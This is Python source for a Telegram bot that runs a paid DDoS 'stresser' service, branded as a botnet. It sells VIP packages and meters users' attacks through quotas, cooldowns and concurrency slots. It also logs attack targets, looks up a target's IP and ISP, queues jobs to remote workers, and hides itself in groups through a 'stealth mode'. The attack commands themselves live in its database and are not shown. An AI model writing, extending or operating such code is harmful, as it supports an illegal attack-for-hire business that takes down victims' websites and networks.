# ═══════════════════════════════════════════════════════════════
#   CYBER STRESSERS VN v5.5 — CLEAN + SLOT + BLACKLIST WILDCARD
# ═══════════════════════════════════════════════════════════════

import time
import asyncio
import socket
import os
import sys
import signal
import sqlite3
import psutil
import random
import string
import logging
import csv
import io
import secrets
from collections import Counter, defaultdict
from functools import wraps
from urllib import parse
from datetime import datetime, timedelta
from html import escape
from types import SimpleNamespace

import httpx
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.error import BadRequest
from telegram.ext import (
    ApplicationBuilder, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes
)
from pytz import timezone
from aiohttp import web

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.FileHandler('bot.log', encoding='utf-8'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

TOKEN = os.environ.get('BOT_TOKEN')
if not TOKEN:
    logger.critical("❌ Thiếu BOT_TOKEN environment variable!")
    sys.exit(1)

ORIGINAL_ADMINS = [6365140337]
DB_FILE = 'bot_database.db'
GROUP_LINK = "https://t.me/srv_down"
BOT_USERNAME = "@zzentra_bot"
VIP_PRICES = {
    "VIP1": "199,000đ",
    "VIP2": "350,000đ",
    "VIP3": "600,000đ",
    "VIP4": "1,000,000đ",
}
START_TIME = time.time()

active_users = Counter()
user_cooldowns = {}
scheduled_tasks = {}
looping_tasks = {}
paused_tasks = {}
user_locks = defaultdict(asyncio.Lock)
attack_queue = []
user_attack_tasks = defaultdict(set)
_queue_seq = 0
MAX_QUEUE_PER_USER = 1

worker_registry = {}
remote_pending_jobs = {}
remote_running_jobs = {}
WORKER_TIMEOUT = 120
REMOTE_JOB_GRACE = 45

_vip_cache = {}
_methods_cache = None
_methods_cache_ts = 0

_cmd_timestamps = defaultdict(list)
_db_lock = asyncio.Lock()

async_client = httpx.AsyncClient(timeout=10.0, follow_redirects=True)

_db_conn = None

def get_db_conn():
    global _db_conn
    if _db_conn is None:
        _db_conn = sqlite3.connect(DB_FILE, check_same_thread=False, timeout=20)
        _db_conn.execute('PRAGMA journal_mode=WAL')
        _db_conn.execute('PRAGMA synchronous=NORMAL')
    return _db_conn


def init_db():
    conn = get_db_conn()
    c = conn.cursor()

    c.execute('''CREATE TABLE IF NOT EXISTS methods (
        name TEXT PRIMARY KEY, type TEXT, url TEXT, time INTEGER, visibility TEXT, command TEXT,
        enabled INTEGER DEFAULT 1, description TEXT DEFAULT '', category TEXT DEFAULT 'Chung',
        max_time INTEGER DEFAULT 0)''')
    c.execute('CREATE TABLE IF NOT EXISTS groups_allowed (group_id INTEGER PRIMARY KEY)')
    c.execute('CREATE TABLE IF NOT EXISTS blacklist (domain TEXT PRIMARY KEY)')
    c.execute('CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT)')
    c.execute('CREATE TABLE IF NOT EXISTS admins (user_id INTEGER PRIMARY KEY)')
    c.execute('CREATE TABLE IF NOT EXISTS private_allowed (user_id INTEGER PRIMARY KEY)')
    c.execute('CREATE TABLE IF NOT EXISTS attack_logs (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, target TEXT, method TEXT, duration INTEGER, time_at TEXT)')
    c.execute('CREATE TABLE IF NOT EXISTS joined_users (user_id INTEGER PRIMARY KEY, bonus_quota INTEGER DEFAULT 0)')
    c.execute('CREATE TABLE IF NOT EXISTS vip_packages (package_name TEXT PRIMARY KEY, max_time INTEGER, quota INTEGER, can_spam INTEGER, can_schedule INTEGER, cooldown INTEGER, max_concurrent INTEGER)')
    c.execute('CREATE TABLE IF NOT EXISTS vip_users (user_id KEY PRIMARY KEY, package_name TEXT, custom_max_time INTEGER DEFAULT NULL, custom_quota INTEGER DEFAULT NULL, custom_cooldown INTEGER DEFAULT NULL, custom_max_concurrent INTEGER DEFAULT NULL)')

    c.execute('''CREATE TABLE IF NOT EXISTS scheduled_jobs (
        task_id TEXT PRIMARY KEY, user_id INTEGER, command TEXT, run_at TEXT,
        method TEXT, url TEXT, time INTEGER, is_spam INTEGER, chat_id INTEGER,
        message_id INTEGER, username TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS tickets (
        id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, content TEXT,
        status TEXT DEFAULT 'open', created_at TEXT, replied_at TEXT, reply TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS stats_daily (
        date TEXT PRIMARY KEY, attacks INTEGER DEFAULT 0, unique_users INTEGER DEFAULT 0)''')
    c.execute('''CREATE TABLE IF NOT EXISTS vip_reminders (
        user_id INTEGER, expires_at TEXT, threshold INTEGER, sent_at TEXT,
        PRIMARY KEY (user_id, expires_at, threshold))''')
    c.execute('''CREATE TABLE IF NOT EXISTS quota_usage (
        user_id INTEGER, date TEXT, used INTEGER DEFAULT 0,
        PRIMARY KEY (user_id, date))''')
    c.execute('''CREATE TABLE IF NOT EXISTS banned_users (
        user_id INTEGER PRIMARY KEY, reason TEXT, banned_at TEXT,
        expires_at TEXT, banned_by INTEGER)''')
    c.execute('''CREATE TABLE IF NOT EXISTS referrals (
        referred_id INTEGER PRIMARY KEY, referrer_id INTEGER, created_at TEXT,
        reward_type TEXT, reward_amount INTEGER)''')
    c.execute('CREATE INDEX IF NOT EXISTS idx_referrals_referrer ON referrals(referrer_id)')
    c.execute('CREATE INDEX IF NOT EXISTS idx_attack_logs_user ON attack_logs(user_id, id)')
    c.execute('CREATE INDEX IF NOT EXISTS idx_attack_logs_user_time ON attack_logs(user_id, time_at)')

    try:
        c.execute('ALTER TABLE vip_users ADD COLUMN expires_at TEXT')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE scheduled_jobs ADD COLUMN username TEXT')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE joined_users ADD COLUMN bonus_quota INTEGER DEFAULT 0')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE methods ADD COLUMN enabled INTEGER DEFAULT 1')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE methods ADD COLUMN description TEXT DEFAULT ""')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE methods ADD COLUMN category TEXT DEFAULT "Chung"')
    except sqlite3.OperationalError:
        pass
    try:
        c.execute('ALTER TABLE methods ADD COLUMN max_time INTEGER DEFAULT 0')
        c.execute('UPDATE methods SET max_time = time WHERE max_time IS NULL OR max_time = 0')
    except sqlite3.OperationalError:
        pass

    defaults = [
        ("bot_active", "1"),
        ("stealth_mode", "1"),
        ("member_cooldown", "30"),
        ("member_max_concurrent", "1"),
        ("member_global_max_time", "60"),
        ("global_max_concurrent", "2"),
        ("member_daily_quota", "20"),
        ("backup_keep", "7"),
        ("backup_hour", "3"),
        ("referral_vip_days", "1"),
        ("referral_quota_bonus", "5"),
        ("worker_mode", "auto"),
    ]
    for k, v in defaults:
        c.execute('INSERT OR IGNORE INTO settings (key, value) VALUES (?, ?)', (k, v))

    c.execute('INSERT OR IGNORE INTO vip_packages VALUES ("VIP1", 60, 0, 0, 0, 30, 2)')
    conn.commit()
    logger.info("✅ Database initialized")


def db_query(query, params=(), fetch=False):
    try:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute(query, params)
        conn.commit()
        if fetch:
            return c.fetchall()
    except sqlite3.Error as e:
        logger.error(f"DB Error: {e} | Query: {query[:80]}")
        return [] if fetch else None


async def safe_db_update(query, params=()):
    async with _db_lock:
        return db_query(query, params)


async def fetch_with_retry(url, retries=3, timeout=5):
    for i in range(retries):
        try:
            return await async_client.get(url, timeout=timeout)
        except Exception as e:
            if i == retries - 1:
                logger.warning(f"HTTP retry failed: {url} | {e}")
                raise
            await asyncio.sleep(2 ** i)


def rate_limit(user_id, max_per_sec=3):
    now = time.time()
    _cmd_timestamps[user_id] = [t for t in _cmd_timestamps[user_id] if now - t < 1]
    if len(_cmd_timestamps[user_id]) >= max_per_sec:
        return False
    _cmd_timestamps[user_id].append(now)
    return True


def rate_limit_decorator(max_per_sec=3):
    def decorator(func):
        @wraps(func)
        async def wrapper(update, context, *args, **kwargs):
            uid = update.effective_user.id if update.effective_user else None
            if uid and not is_admin(uid) and not rate_limit(uid, max_per_sec):
                try:
                    await update.message.reply_text("⚠️ <b>Chậm thôi bạn ơi!</b>", parse_mode='HTML')
                except Exception:
                    pass
                return
            return await func(update, context, *args, **kwargs)
        return wrapper
    return decorator


def get_vip_config(user_id):
    now = time.time()
    if user_id in _vip_cache:
        cfg, exp = _vip_cache[user_id]
        if now < exp:
            return cfg

    res = db_query('SELECT package_name, custom_max_time, custom_quota, custom_cooldown, custom_max_concurrent, expires_at FROM vip_users WHERE user_id=?', (user_id,), fetch=True)
    if not res:
        _vip_cache[user_id] = (None, now + 30)
        return None

    package_name, c_time, c_quota, c_cd, c_cc, exp_at = res[0]

    if exp_at:
        try:
            exp_dt = datetime.strptime(exp_at, '%d-%m-%Y %H:%M').replace(
                tzinfo=timezone('Asia/Ho_Chi_Minh')
            )
            if exp_dt < datetime.now(timezone('Asia/Ho_Chi_Minh')):
                # Để vip_reminder_loop gửi thông báo hết hạn rồi mới xóa.
                _vip_cache[user_id] = (None, now + 30)
                return None
        except Exception:
            pass

    pkg_res = db_query('SELECT max_time, quota, can_spam, can_schedule, cooldown, max_concurrent FROM vip_packages WHERE package_name=?', (package_name,), fetch=True)
    if not pkg_res:
        _vip_cache[user_id] = (None, now + 30)
        return None

    p_time, p_quota, p_spam, p_sch, p_cd, p_cc = pkg_res[0]
    cfg = {
        'package': package_name,
        'max_time': c_time if c_time is not None else p_time,
        'quota': c_quota if c_quota is not None else p_quota,
        'can_spam': p_spam, 'can_schedule': p_sch,
        'cooldown': c_cd if c_cd is not None else p_cd,
        'max_concurrent': c_cc if c_cc is not None else p_cc,
        'expires_at': exp_at
    }
    _vip_cache[user_id] = (cfg, now + 30)
    return cfg


def invalidate_vip_cache(user_id=None):
    global _vip_cache
    if user_id:
        _vip_cache.pop(user_id, None)
    else:
        _vip_cache.clear()


def get_all_methods(force=False):
    global _methods_cache, _methods_cache_ts
    if force or _methods_cache is None or time.time() - _methods_cache_ts > 60:
        rows = db_query(
            'SELECT name, type, url, time, visibility, command, enabled, description, category, max_time '
            'FROM methods', fetch=True
        )
        _methods_cache = {
            r[0]: {
                'type': r[1], 'url': r[2], 'time': r[3], 'visibility': r[4], 'command': r[5],
                'enabled': 1 if r[6] is None else int(r[6]),
                'description': r[7] or '',
                'category': r[8] or 'Chung',
                'max_time': r[9] or 0,
            }
            for r in rows
        }
        _methods_cache_ts = time.time()
    return _methods_cache


def is_blacklisted(url_or_domain):
    """
    Blacklist 2 cách:
    1. Exact    : "google.com"     → chặn đúng google.com
    2. Wildcard : "*.edu.vn"       → chặn edu.vn + mọi sub.edu.vn
    """
    try:
        if '://' in url_or_domain:
            domain = parse.urlsplit(url_or_domain).netloc.lower()
        else:
            domain = url_or_domain.lower().strip()
    except Exception:
        return False

    domain = domain.split(':')[0]
    if not domain:
        return False

    rows = db_query('SELECT domain FROM blacklist', fetch=True)
    if not rows:
        return False

    for (bl, ) in rows:
        bl = (bl or '').lower().strip()
        if not bl:
            continue

        if bl.startswith('*.'):
            suffix = bl[2:]
            if domain == suffix or domain.endswith('.' + suffix):
                return True
        else:
            if domain == bl:
                return True

    return False


def invalidate_methods_cache():
    global _methods_cache
    _methods_cache = None


async def auto_delete(msg, delay=30):
    await asyncio.sleep(delay)
    try:
        await msg.delete()
    except Exception:
        pass


def is_admin(user_id):
    if user_id in ORIGINAL_ADMINS: return True
    res = db_query('SELECT user_id FROM admins WHERE user_id=?', (user_id,), fetch=True)
    return bool(res)


def check_private_allowed(user_id):
    if is_admin(user_id): return True
    res = db_query('SELECT user_id FROM private_allowed WHERE user_id=?', (user_id,), fetch=True)
    return bool(res)


def log_attack(user_id, username, target, method, duration):
    time_vn = get_thoi_gian_vn()
    db_query('INSERT INTO attack_logs (user_id, username, target, method, duration, time_at) VALUES (?, ?, ?, ?, ?, ?)',
             (user_id, username, target, method, duration, time_vn))
    today = datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%d-%m-%Y')
    db_query('INSERT INTO stats_daily (date, attacks, unique_users) VALUES (?, 1, 1) ON CONFLICT(date) DO UPDATE SET attacks = attacks + 1',
             (today,))
    db_query(
        'INSERT INTO quota_usage (user_id, date, used) VALUES (?, ?, 1) '
        'ON CONFLICT(user_id, date) DO UPDATE SET used = used + 1',
        (user_id, today)
    )


def get_bot_state():
    res = db_query('SELECT value FROM settings WHERE key="bot_active"', fetch=True)
    return res[0][0] == "1" if res else True


def set_bot_state(active):
    db_query('UPDATE settings SET value=? WHERE key="bot_active"', ("1" if active else "0",))


def get_stealth_mode():
    res = db_query('SELECT value FROM settings WHERE key="stealth_mode"', fetch=True)
    return res[0][0] == "1" if res else False


def set_stealth_mode(active):
    db_query('REPLACE INTO settings (key, value) VALUES ("stealth_mode", ?)', ("1" if active else "0",))


def get_system_setting(key, default_val):
    res = db_query('SELECT value FROM settings WHERE key=?', (key,), fetch=True)
    return res[0][0] if res else default_val


def check_vip_status(user_id):
    return get_vip_config(user_id) is not None


def get_user_cooldown(user_id):
    if is_admin(user_id): return 0
    vip_cfg = get_vip_config(user_id)
    if vip_cfg: return vip_cfg['cooldown']
    res = db_query('SELECT value FROM settings WHERE key="member_cooldown"', fetch=True)
    return int(res[0][0]) if res else 30


def get_running_tasks_count(user_id):
    if is_admin(user_id): return 0
    return active_users.get(user_id, 0)


def get_global_running_count():
    return sum(active_users.values())


def _online_worker_slots():
    now = time.time()
    return sum(
        max(1, int(w.get('max_slots', 1) or 1))
        for w in worker_registry.values()
        if now - w.get('last_seen', 0) <= WORKER_TIMEOUT
    )


def get_global_max_concurrent():
    try:
        configured = int(get_system_setting("global_max_concurrent", "2"))
    except (TypeError, ValueError):
        configured = 2
    try:
        if get_system_setting("worker_mode", "auto") != "off":
            worker_slots = _online_worker_slots()
            if worker_slots > configured:
                return worker_slots
    except Exception:
        pass
    return configured


async def lay_ip_va_isp(url):
    try:
        loop = asyncio.get_running_loop()
        hostname = parse.urlsplit(url).netloc
        ip = await loop.run_in_executor(None, socket.gethostbyname, hostname)
        response = await fetch_with_retry(f"http://ip-api.com/json/{ip}")
        return ip, response.json() if response.status_code == 200 else {}
    except Exception:
        return None, {}


def get_thoi_gian_vn():
    return datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%H:%M:%S | %d-%m-%Y')


def _today_vn():
    return datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%d-%m-%Y')


def get_user_today_usage(user_id):
    rows = db_query(
        'SELECT used FROM quota_usage WHERE user_id=? AND date=?',
        (user_id, _today_vn()), fetch=True
    )
    return rows[0][0] if rows else 0


def get_user_bonus_quota(user_id):
    rows = db_query('SELECT bonus_quota FROM joined_users WHERE user_id=?', (user_id,), fetch=True)
    try:
        return max(0, int(rows[0][0] or 0)) if rows else 0
    except (TypeError, ValueError):
        return 0


def get_user_quota_limit(user_id):
    """Trả về quota/ngày. 0 = không giới hạn."""
    if is_admin(user_id):
        return 0
    cfg = get_vip_config(user_id)
    if cfg:
        try:
            base = max(0, int(cfg.get('quota') or 0))
        except (TypeError, ValueError):
            return 0
    else:
        try:
            base = max(0, int(get_system_setting("member_daily_quota", "20")))
        except (TypeError, ValueError):
            base = 20
    if base <= 0:
        return 0
    return base + get_user_bonus_quota(user_id)


def get_quota_status(user_id):
    limit = get_user_quota_limit(user_id)
    used = get_user_today_usage(user_id)
    unlimited = limit <= 0
    return {
        'limit': limit,
        'used': used,
        'remaining': None if unlimited else max(0, limit - used),
        'unlimited': unlimited,
    }


def has_quota(user_id):
    st = get_quota_status(user_id)
    return st['unlimited'] or st['remaining'] > 0


def _quota_label(user_id):
    st = get_quota_status(user_id)
    if st['unlimited']:
        return "♾ Không giới hạn"
    return f"<b>{st['remaining']}/{st['limit']}</b>"


def _quota_line(user_id):
    return f"🎫 Quota hôm nay: {_quota_label(user_id)}"


def _quota_exhausted_text(user_id):
    st = get_quota_status(user_id)
    return (
        "🎫 <b>Hết quota hôm nay!</b>\n\n"
        f"📊 Đã dùng: <b>{st['used']}/{st['limit']}</b>\n"
        "⏳ Quota reset lúc 00:00 (giờ Việt Nam).\n"
        "💎 Nâng cấp VIP hoặc liên hệ Admin để tăng giới hạn."
    )


def _parse_ban_expiry(expires_at):
    if not expires_at:
        return None
    try:
        return datetime.strptime(expires_at, '%d-%m-%Y %H:%M').replace(
            tzinfo=timezone('Asia/Ho_Chi_Minh')
        )
    except Exception:
        return None


def get_active_ban(user_id):
    if is_admin(user_id):
        return None
    rows = db_query(
        'SELECT reason, expires_at FROM banned_users WHERE user_id=?',
        (user_id,), fetch=True
    )
    if not rows:
        return None
    reason, expires_at = rows[0]
    exp = _parse_ban_expiry(expires_at)
    if exp and exp <= datetime.now(timezone('Asia/Ho_Chi_Minh')):
        db_query('DELETE FROM banned_users WHERE user_id=?', (user_id,))
        return None
    return {'reason': reason or 'Không có lý do', 'expires_at': expires_at}


def is_banned(user_id):
    return get_active_ban(user_id) is not None


def _ban_text(ban):
    exp = ban.get('expires_at')
    if exp:
        expiry = f"⏰ Hết hạn: <b>{escape(str(exp))}</b>"
    else:
        expiry = "⏰ Hết hạn: <b>Vĩnh viễn</b>"
    return (
        "🚫 <b>Bạn đã bị cấm sử dụng bot</b>\n\n"
        f"📝 Lý do: <b>{escape(str(ban.get('reason', 'Không có lý do')))}</b>\n"
        f"{expiry}\n\n"
        "<i>Vui lòng liên hệ Admin nếu cần hỗ trợ.</i>"
    )


def _get_rank(user_id):
    if is_admin(user_id):
        return "👑", "SUPREME ADMIN"
    cfg = get_vip_config(user_id)
    if cfg:
        return "💎", f"{cfg['package']} PREMIUM"
    return "🔰", "MEMBER"


async def check_private_block(update):
    user_id = update.message.from_user.id
    ban = get_active_ban(user_id)
    if ban:
        if update.message.chat.type == 'private' or not get_stealth_mode():
            try:
                msg = await update.message.reply_text(_ban_text(ban), parse_mode='HTML')
                asyncio.create_task(auto_delete(msg, 30))
            except Exception:
                pass
        return True
    if update.message.chat.type == 'private' and not is_admin(user_id) and not check_private_allowed(user_id):
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("💬 THAM GIA NHÓM", url=GROUP_LINK)]])
        msg = await update.message.reply_text(
            "🚫 <b>TRUY CẬP BỊ CHẶN</b>\n\n"
            "⚠️ <b>CẢNH BÁO HỆ THỐNG</b>\n\n"
            "Để bảo vệ tài nguyên VPS, các lệnh\n"
            "điều khiển tấn công chỉ được thực thi\n"
            "tại <b>Nhóm chính thức</b> hoặc tài khoản\n"
            "được cấp quyền riêng.\n\n"
            "👉 <i>Vui lòng vào nhóm để sử dụng!</i>",
            parse_mode='HTML', reply_markup=kb
        )
        asyncio.create_task(auto_delete(msg, 60))
        return True
    return False


async def tele_backup_db(context):
    try:
        if os.path.exists(DB_FILE):
            for admin_id in ORIGINAL_ADMINS:
                with open(DB_FILE, 'rb') as db_file:
                    await context.bot.send_document(
                        chat_id=admin_id, document=db_file, filename=DB_FILE,
                        caption=(
                            "⚡ <b>Sao lưu Database</b>\n\n"
                            f"📦 File  : <code>{DB_FILE}</code>\n"
                            f"🕒 Time  : <code>{get_thoi_gian_vn()}</code>\n"
                            f"✅ Status: <b>Backup thành công</b>"
                        ),
                        parse_mode='HTML'
                    )
    except Exception as e:
        logger.error(f"Backup error: {e}")


def _backup_dir():
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), 'backups')


def _backup_files():
    backup_dir = _backup_dir()
    if not os.path.isdir(backup_dir):
        return []
    files = [
        os.path.join(backup_dir, name)
        for name in os.listdir(backup_dir)
        if name.startswith('bot_database_') and name.endswith('.db')
    ]
    files.sort(key=lambda p: os.path.getmtime(p))
    return files


def create_db_backup():
    if not os.path.exists(DB_FILE):
        raise FileNotFoundError(DB_FILE)
    backup_dir = _backup_dir()
    os.makedirs(backup_dir, exist_ok=True)
    stamp = datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%Y%m%d_%H%M%S')
    path = os.path.join(backup_dir, f'bot_database_{stamp}.db')
    src = sqlite3.connect(DB_FILE)
    dst = sqlite3.connect(path)
    try:
        src.backup(dst)
    finally:
        dst.close()
        src.close()
    return path


def prune_backups(keep):
    keep = max(1, int(keep))
    files = _backup_files()
    while len(files) > keep:
        oldest = files.pop(0)
        try:
            os.remove(oldest)
        except OSError:
            pass


async def _send_backup_to_admins(app, path, keep):
    caption = (
        "💾 <b>Auto Backup Database</b>\n\n"
        f"📦 File: <code>{escape(os.path.basename(path))}</code>\n"
        f"🕒 Time: <code>{get_thoi_gian_vn()}</code>\n"
        f"🗂 Giữ lại local: <b>{keep}</b> bản gần nhất\n"
        "✅ <b>Backup tự động qua Telegram</b>"
    )
    sent = 0
    for admin_id in ORIGINAL_ADMINS:
        try:
            with open(path, 'rb') as doc:
                await app.bot.send_document(
                    chat_id=admin_id,
                    document=doc,
                    filename=os.path.basename(path),
                    caption=caption,
                    parse_mode='HTML'
                )
            sent += 1
        except Exception as e:
            logger.warning(f"Auto backup send fail admin={admin_id}: {e}")
    return sent


async def auto_backup_loop(app):
    await asyncio.sleep(30)
    while True:
        try:
            now = datetime.now(timezone('Asia/Ho_Chi_Minh'))
            try:
                backup_hour = int(get_system_setting("backup_hour", "3"))
            except (TypeError, ValueError):
                backup_hour = 3
            today = now.strftime('%Y-%m-%d')
            last = get_system_setting("last_auto_backup_date", "")
            if now.hour >= backup_hour and last != today:
                path = await asyncio.to_thread(create_db_backup)
                try:
                    keep = int(get_system_setting("backup_keep", "7"))
                except (TypeError, ValueError):
                    keep = 7
                await asyncio.to_thread(prune_backups, keep)
                sent = await _send_backup_to_admins(app, path, keep)
                if sent:
                    db_query(
                        'REPLACE INTO settings (key, value) VALUES ("last_auto_backup_date", ?)',
                        (today,)
                    )
                    logger.info(f"💾 Auto backup sent: {os.path.basename(path)} (keep={keep}, sent={sent})")
                else:
                    logger.warning("Auto backup created but Telegram send failed; will retry")
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"Auto backup error: {e}")
        await asyncio.sleep(600)


async def set_backup_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 1:
        keep = get_system_setting("backup_keep", "7")
        hour = get_system_setting("backup_hour", "3")
        return await update.message.reply_text(
            "💾 <b>Cấu hình auto backup</b>\n\n"
            "📤 File DB được gửi về Telegram Admin mỗi ngày.\n"
            f"🗂 Giữ lại: <b>{keep}</b> bản gần nhất\n"
            f"🕒 Giờ chạy: <b>{hour}:00</b> (giờ VN)\n\n"
            "📝 <b>Cú pháp:</b> <code>/setbackup [keep] [hour]</code>\n"
            "VD: <code>/setbackup 7 3</code>",
            parse_mode='HTML'
        )
    try:
        keep = int(context.args[0])
        hour = int(context.args[1]) if len(context.args) > 1 else int(get_system_setting("backup_hour", "3"))
    except (ValueError, TypeError):
        return await update.message.reply_text("⚠️ <b>Tham số phải là số!</b>", parse_mode='HTML')
    if keep < 1 or keep > 100:
        return await update.message.reply_text("⚠️ <b>keep phải từ 1 đến 100!</b>", parse_mode='HTML')
    if hour < 0 or hour > 23:
        return await update.message.reply_text("⚠️ <b>hour phải từ 0 đến 23!</b>", parse_mode='HTML')

    db_query('REPLACE INTO settings (key, value) VALUES ("backup_keep", ?)', (str(keep),))
    db_query('REPLACE INTO settings (key, value) VALUES ("backup_hour", ?)', (str(hour),))
    await update.message.reply_text(
        f"✅ <b>Đã cập nhật auto backup</b>\n"
        f"🗂 Giữ lại: <b>{keep}</b> bản\n"
        f"🕒 Giờ chạy: <b>{hour}:00</b>",
        parse_mode='HTML'
    )


async def backup_list_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    files = _backup_files()
    if not files:
        return await update.message.reply_text("📭 <b>Chưa có backup tự động nào.</b>", parse_mode='HTML')
    lines = ["🗂 <b>Backup gần đây</b>", ""]
    for path in reversed(files[-10:]):
        size = os.path.getsize(path) / 1024
        lines.append(f"• <code>{escape(os.path.basename(path))}</code> — {size:.1f} KB")
    await update.message.reply_text("\n".join(lines), parse_mode='HTML')


# ═══════════════════════════════════════════════════════════════
#             🎛️ PANEL SYSTEM — MOBILE-FIRST
# ═══════════════════════════════════════════════════════════════

def _display_name(user):
    if getattr(user, "username", None):
        return f"@{escape(user.username)}"
    return escape(getattr(user, "first_name", None) or "bạn")


async def safe_cb_answer(q, text=None, show_alert=False):
    """Trả lời callback an toàn (bỏ qua lỗi query hết hạn / đã answer)."""
    try:
        if text:
            await q.answer(text, show_alert=show_alert)
        else:
            await q.answer()
    except Exception:
        pass


async def edit_or_reply(msg, text, reply_markup=None):
    """Sửa tin nhắn hiện tại; nếu không sửa được thì gửi tin mới."""
    try:
        await msg.edit_text(
            text, parse_mode='HTML', reply_markup=reply_markup,
            disable_web_page_preview=True
        )
        return msg
    except BadRequest as e:
        if "message is not modified" in str(e).lower():
            return msg
    except Exception:
        pass
    try:
        return await msg.reply_text(
            text, parse_mode='HTML', reply_markup=reply_markup,
            disable_web_page_preview=True
        )
    except Exception:
        return None


def _fake_callback_update(update):
    """Tạo Update giả để tái dùng màn hình callback cho lệnh dạng text."""
    class _FakeQuery:
        def __init__(self, msg, user):
            self.message = msg
            self.from_user = user

        async def answer(self, *args, **kwargs):
            pass

    class _FakeUpdate:
        def __init__(self, msg, user):
            self.callback_query = _FakeQuery(msg, user)
            self.effective_user = user
            self.effective_message = msg
            self.message = msg

    return _FakeUpdate(update.message, update.effective_user)


def _expiry_line(expires_at):
    if not expires_at:
        return ""
    try:
        vn_tz = timezone('Asia/Ho_Chi_Minh')
        exp = datetime.strptime(expires_at, '%d-%m-%Y %H:%M').replace(tzinfo=vn_tz)
        left = exp - datetime.now(vn_tz)
        if left.total_seconds() > 0 and left.days >= 1:
            return f"\n⏰ Hết hạn: <b>{escape(expires_at)}</b> · còn {left.days} ngày"
    except Exception:
        pass
    return f"\n⏰ Hết hạn: <b>{escape(expires_at)}</b>"


def _build_profile_text(user_id):
    if is_admin(user_id):
        return (
            "👑 <b>Hồ sơ Admin</b>\n\n"
            f"🆔 ID: <code>{user_id}</code>\n"
            "🎖 Cấp bậc: <b>⚡ SUPREME ADMIN</b>\n"
            "♾ Quyền: <b>Vô hạn</b>\n"
            "🎫 Quota hôm nay: <b>♾ Không giới hạn</b>"
        )

    cfg = get_vip_config(user_id)
    if cfg:
        spam_st = "✅" if cfg['can_spam'] else "❌"
        sch_st = "✅" if cfg['can_schedule'] else "❌"
        return (
            "👑 <b>Hồ sơ VIP</b>\n\n"
            f"🆔 ID: <code>{user_id}</code>\n"
            f"📦 Gói: <b>{escape(str(cfg['package']))}</b>\n"
            "🎖 Cấp bậc: <b>💎 PREMIUM</b>"
            f"{_expiry_line(cfg.get('expires_at'))}\n\n"
            f"⏳ Max time: <b>{cfg['max_time']}s</b>\n"
            f"📶 Slots: <b>{cfg['max_concurrent']}</b>\n"
            f"❄️ Cooldown: <b>{cfg['cooldown']}s</b>\n"
            f"{_quota_line(user_id)}\n"
            f"🔄 Spam: {spam_st}\n"
            f"⏰ Schedule: {sch_st}"
        )

    dm_cd = get_user_cooldown(user_id)
    mmc = get_system_setting("member_max_concurrent", "1")
    global_max = get_global_max_concurrent()
    global_now = get_global_running_count()
    user_now = get_running_tasks_count(user_id)
    return (
        "👤 <b>Hồ sơ Member</b>\n\n"
        f"🆔 ID: <code>{user_id}</code>\n"
        "🎖 Cấp bậc: <b>🔰 MEMBER</b>\n\n"
        f"📶 Slot của bạn: <b>{user_now}/{mmc}</b>\n"
        f"🌐 Slot toàn cục: <b>{global_now}/{global_max}</b>\n"
        f"❄️ Cooldown: <b>{dm_cd}s</b>\n"
        f"{_quota_line(user_id)}\n\n"
        "💡 <i>Nâng cấp VIP để mở khóa toàn bộ!</i>"
    )


async def show_main_menu(update, context, edit=False):
    user = update.effective_user
    user_id = user.id
    uname = _display_name(user)
    rank_icon, rank_text = _get_rank(user_id)

    active = get_bot_state()
    bot_icon, bot_text = ("🟢", "Online") if active else ("🔴", "Bảo trì")
    vip_cfg = get_vip_config(user_id)

    account_lines = [
        f"👋 <b>{uname}</b>",
        f"{rank_icon} {escape(rank_text)}",
    ]
    queued_count = sum(1 for job in attack_queue if job['user_id'] == user_id)
    if queued_count:
        account_lines.append(f"⏳ Đang chờ: <b>{queued_count}</b>")

    if is_admin(user_id):
        account_lines.append("♾ Toàn quyền")
    else:
        max_slots = vip_cfg['max_concurrent'] if vip_cfg else int(get_system_setting("member_max_concurrent", "1"))
        cd = get_user_cooldown(user_id)
        remain = max(0, int(cd - (time.time() - user_cooldowns.get(user_id, 0))))
        account_lines.append(f"❄️ Cooldown: <b>{remain or cd}s</b>")
        account_lines.append(f"📶 Slot: <b>{get_running_tasks_count(user_id)}/{max_slots}</b>")
        exp_line = _expiry_line(vip_cfg.get('expires_at') if vip_cfg else None)
        if exp_line:
            account_lines.append(exp_line.strip())
        account_lines.append(_quota_line(user_id))

    text = (
        "⚡ <b>ZZENTRA BOTNET</b>\n"
        f"{bot_icon} <b>{bot_text}</b> · "
        f"{get_global_running_count()}/{get_global_max_concurrent()} slot\n\n"
        f"<blockquote>{chr(10).join(account_lines)}</blockquote>\n\n"
        "<i>Chọn chức năng bên dưới 👇</i>"
    )

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("⚔️ Tấn công", callback_data="menu:attack"),
         InlineKeyboardButton("⏰ Đặt lịch", callback_data="cmd:schedule")],
